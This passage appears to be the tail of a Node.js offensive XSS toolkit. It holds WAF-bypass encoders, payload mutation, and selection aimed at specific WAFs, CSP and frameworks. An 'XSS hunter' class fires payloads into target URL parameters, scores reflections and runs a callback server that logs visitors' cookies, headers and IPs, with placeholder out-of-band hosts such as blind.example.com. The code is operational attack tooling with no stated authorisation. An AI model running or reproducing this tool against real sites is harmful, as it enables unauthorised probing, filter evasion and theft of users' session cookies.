  ...FRAMEWORK_XSS, ...OOB_PAYLOADS, ...SANITIZER_BYPASS
];

// ═══════════════════════════════════════════════════════════════════════════════
// ENCODERS pour WAF bypass
// ═══════════════════════════════════════════════════════════════════════════════

const ENCODERS = {
  htmlEntities: (s) => s.replace(/./g, c => `&#${c.charCodeAt(0)};`),
  htmlEntitiesHex: (s) => s.replace(/./g, c => `&#x${c.charCodeAt(0).toString(16)};`),
  urlEncode: (s) => encodeURIComponent(s),
  urlEncodeDouble: (s) => encodeURIComponent(encodeURIComponent(s)),
  unicodeEscape: (s) => s.replace(/./g, c => `\\u${c.charCodeAt(0).toString(16).padStart(4,'0')}`),
  base64: (s) => Buffer.from(s).toString('base64'),
  hexEscape: (s) => s.replace(/./g, c => `\\x${c.charCodeAt(0).toString(16).padStart(2,'0')}`),
  case: (s) => s.split('').map((c,i) => i % 2 ? c.toUpperCase() : c.toLowerCase()).join(''),
  spaceToTab: (s) => s.replace(/ /g, '\t'),
  spaceToSlash: (s) => s.replace(/ /g, '/'),
  spaceToComment: (s) => s.replace(/ /g, '/**/'),
  nullBytes: (s) => s.split('').join('%00'),
  overlongUtf8: (s) => s.replace(/./g, c => {
    const code = c.charCodeAt(0);
    if (code < 0x80) return `%C0%${code.toString(16).padStart(2,'0')}`;
    return c;
  }),
  utf7: (s) => Buffer.from(s).toString('base64').replace(/=+$/, '').replace(/\+/g, '-').replace(/\//g, '_'),
  mixedEncoding: (s) => {
    // Mix multiple encodings
    let r = '';
    for (const c of s) {
      const rnd = Math.random();
      if (rnd < 0.33) r += `&#${c.charCodeAt(0)};`;
      else if (rnd < 0.66) r += `\\u${c.charCodeAt(0).toString(16).padStart(4,'0')}`;
      else r += c;
    }
    return r;
  }
};

// ═══════════════════════════════════════════════════════════════════════════════
// MUTATION GENERATOR
// ═══════════════════════════════════════════════════════════════════════════════

function mutate(payload, techniques = ['case','spaceToSlash','htmlEntitiesHex','urlEncode','unicodeEscape','base64']) {
  const out = [{ payload, tech: 'original' }];
  for (const t of techniques) {
    if (ENCODERS[t]) {
      try {
        out.push({ payload: ENCODERS[t](payload), tech: t });
      } catch {}
    }
  }
  return out;
}

// ═══════════════════════════════════════════════════════════════════════════════
// CONTEXTUAL PICKER
// ═══════════════════════════════════════════════════════════════════════════════

function pickForContext(context, { waf, csp, framework, limit = 50 } = {}) {
  let list = ARSENAL.filter(p => p.context === context || p.context === 'any');
  if (waf) {
    const wafSpecific = WAF_BYPASS.filter(p => p.waf === waf || p.waf === 'generic');
    list = list.concat(wafSpecific);
  }
  if (csp) list = list.concat(CSP_BYPASS);
  if (framework) list = list.concat(FRAMEWORK_XSS.filter(p => p.id.includes(framework)));
  // Dedup by id, keep priority to context match
  const seen = new Set();
  return list.filter(p => !seen.has(p.id) && seen.add(p.id)).slice(0, limit);
}

// ═══════════════════════════════════════════════════════════════════════════════
// TARGETED GENERATION WITH CONTEXTUALIZATION
// ═══════════════════════════════════════════════════════════════════════════════

function generatePayloads(target = {}) {
  const {
    url, param, reflectionContext = 'html',
    callback, oob, waf, csp, framework,
    withMutations = false, limit = 100
  } = target;

  let selected = pickForContext(reflectionContext, { waf, csp, framework, limit });

  // Placeholders replacement
  selected = selected.map(p => ({
    ...p,
    payload: p.payload
      .replace(/\{CALLBACK\}/g, callback || `https://blind.example.com/${MARKER}`)
      .replace(/\{OOB\}/g, oob || `${MARKER}.oob.example.com`)
  }));

  if (withMutations) {
    const expanded = [];
    for (const p of selected) {
      const muts = mutate(p.payload);
      for (const m of muts) expanded.push({ ...p, payload: m.payload, mutation: m.tech });
    }
    return expanded.slice(0, limit * 3);
  }
  return selected;
}

// ═══════════════════════════════════════════════════════════════════════════════
// REFLECTION SCORING
// ═══════════════════════════════════════════════════════════════════════════════

function scoreReflection({ payload, body, encoded, context }) {
  let score = 0;
  if (!body || !payload) return { score, verdict: 'no-reflection' };
  const raw = body.includes(payload);
  const neutralised = body.includes(payload.replace(/[<>"'&]/g, ''));
  if (raw) score += 60;
  if (encoded) score -= 30;
  if (context === 'html' && raw) score += 20;
  if (context === 'js' && raw) score += 25;
  if (context === 'attr' && raw) score += 15;
  if (neutralised && !raw) score += 10;
  score = Math.max(0, Math.min(100, score));
  const verdict = score >= 70 ? 'likely-xss' : score >= 40 ? 'suspect' : score >= 10 ? 'reflected-neutralised' : 'no-reflection';
  return { score, verdict };
}

// ═══════════════════════════════════════════════════════════════════════════════
// AUTONOMOUS XSS HUNTER — déploie des payloads et valide les réflexions
// ═══════════════════════════════════════════════════════════════════════════════

class XSSHunter {
  constructor(config = {}) {
    this.config = {
      callbackHost: config.callbackHost || process.env.XSS_CALLBACK_HOST || 'localhost',
      callbackPort: config.callbackPort || process.env.XSS_CALLBACK_PORT || 8080,
      maxConcurrent: config.maxConcurrent || 10,
      requestDelay: config.requestDelay || 1000,
      timeout: config.timeout || 30000,
      verifyReflection: config.verifyReflection !== false,
      ...config
    };
    this.callbacks = new Map();
    this.findings = [];
    this.server = null;
    this.serverPort = null;
  }

  async startCallbackServer() {
    return new Promise((resolve) => {
      this.server = http.createServer((req, res) => {
        const url = new URL(req.url, `http://localhost:${this.config.callbackPort}`);
        const id = url.searchParams.get('id') || crypto.randomBytes(4).toString('hex');
        const data = {
          id,
          timestamp: new Date().toISOString(),
          ip: req.socket.remoteAddress,
          headers: req.headers,
          query: Object.fromEntries(url.searchParams),
          cookies: req.headers.cookie,
          userAgent: req.headers['user-agent'],
          referer: req.headers.referer
        };
        this.callbacks.set(id, data);
        console.log(`[XSS-HUNTER] Callback received: ${id}`);
        res.writeHead(200, { 'Content-Type': 'application/javascript' });
        res.end('/* OK */');
      });
      this.server.listen(this.config.callbackPort, () => {
        this.serverPort = this.config.callbackPort;
        console.log(`[XSS-HUNTER] Callback server listening on port ${this.serverPort}`);
        resolve();
      });
    });
  }

  async stopCallbackServer() {
    if (this.server) {
      await new Promise(r => this.server.close(r));
      this.server = null;
    }
  }

  getCallbackUrl(id) {
    return `http://${this.config.callbackHost}:${this.serverPort}/?id=${id}`;
  }

  async hunt(targetUrl, params = [], options = {}) {
    const {
      context = 'html',
      waf = null,
      csp = null,
      framework = null,
      maxPayloads = 50,
      customPayloads = []
    } = options;

    if (!this.server) await this.startCallbackServer();

    // Générer les payloads
    const payloads = customPayloads.length > 0
      ? customPayloads
      : generatePayloads({
          url: targetUrl,
          reflectionContext: context,
          callback: this.getCallbackUrl('auto'),
          oob: `${crypto.randomBytes(4).toString('hex')}.oob.example.com`,
          waf, csp, framework,
          limit: maxPayloads
        });

    console.log(`[XSS-HUNTER] Testing ${payloads.length} payloads on ${targetUrl}`);

    const results = [];
    for (const p of payloads) {
      for (const param of params) {
        const testUrl = this.injectPayload(targetUrl, param, p.payload);
        try {
          const result = await this.testPayload(testUrl, p, param);
          results.push(result);
          if (result.vulnerable) {
            this.findings.push({
              ...result,
              target: targetUrl,
              parameter: param,
              timestamp: new Date().toISOString()
            });
            console.log(`[XSS-HUNTER] VULNERABLE: ${targetUrl} param=${param} payload=${p.id}`);
          }
        } catch (e) {
          results.push({ ...p, parameter: param, error: e.message });
        }
        // Rate limiting
        await new Promise(r => setTimeout(r, this.config.requestDelay));
      }
    }

    return { results, findings: this.findings };
  }

  injectPayload(baseUrl, param, payload) {
    const url = new URL(baseUrl);
    url.searchParams.set(param, payload);
    return url.toString();
  }

  async testPayload(url, payloadInfo, param) {
    return new Promise((resolve) => {
      const client = url.startsWith('https') ? https : http;
      const req = client.get(url, { timeout: this.config.timeout }, (res) => {
        let body = '';
        res.on('data', chunk => body += chunk);
        res.on('end', () => {
          const reflection = this.config.verifyReflection ? scoreReflection({
            payload: payloadInfo.payload,
            body,
            context: payloadInfo.context
          }) : { score: 0, verdict: 'unchecked' };

          resolve({
            ...payloadInfo,
            parameter: param,
            url,
            statusCode: res.statusCode,
            reflection,
            vulnerable: reflection.verdict === 'likely-xss' || reflection.verdict === 'suspect'
          });
        });
      });
      req.on('error', (err) => resolve({ ...payloadInfo, parameter: param, url, error: err.message }));
      req.on('timeout', () => { req.destroy(); resolve({ ...payloadInfo, parameter: param, url, error: 'timeout' }); });
    });
  }

  getFindings() {
    return this.findings;
  }

  getCallbacks() {
    return Array.from(this.callbacks.values());
  }
}

// ═══════════════════════════════════════════════════════════════════════════════
// STATS & ROUTES
// ═══════════════════════════════════════════════════════════════════════════════

function stats() {
  const byCategory = {};
  const byContext = {};
  const byWaf = {};
  for (const p of ARSENAL) {
    byCategory[p.category] = (byCategory[p.category] || 0) + 1;
    byContext[p.context] = (byContext[p.context] || 0) + 1;
    if (p.waf) byWaf[p.waf] = (byWaf[p.waf] || 0) + 1;
  }
  return { total: ARSENAL.length, byCategory, byContext, byWaf, encoders: Object.keys(ENCODERS).length };
}

function registerRoutes(app) {
  app.get('/api/xss/arsenal', async () => ({ payloads: ARSENAL, stats: stats() }));
  app.get('/api/xss/stats', async () => stats());
  app.post('/api/xss/generate', async (req) => ({ payloads: generatePayloads(req.body || {}) }));
  app.post('/api/xss/mutate', async (req) => ({ mutations: mutate((req.body || {}).payload || '', (req.body || {}).techniques) }));
  app.post('/api/xss/score', async (req) => scoreReflection(req.body || {}));
  app.get('/api/xss/categories', async () => {
    const cats = {};
    ARSENAL.forEach(p => {
      cats[p.category] = cats[p.category] || { count: 0, samples: [] };
      cats[p.category].count++;
      if (cats[p.category].samples.length < 3) cats[p.category].samples.push(p);
    });
    return { categories: cats };
  });
}

module.exports = {
  ARSENAL, CORE_PAYLOADS, DOM_PAYLOADS, FILTER_BYPASS, WAF_BYPASS,
  CSP_BYPASS, MUTATION_XSS, POLYGLOTS, BLIND_PAYLOADS, FRAMEWORK_XSS,
  OOB_PAYLOADS, SANITIZER_BYPASS, ENCODERS,
  mutate, pickForContext, generatePayloads, scoreReflection, stats,
  registerRoutes, XSSHunter, MARKER
};
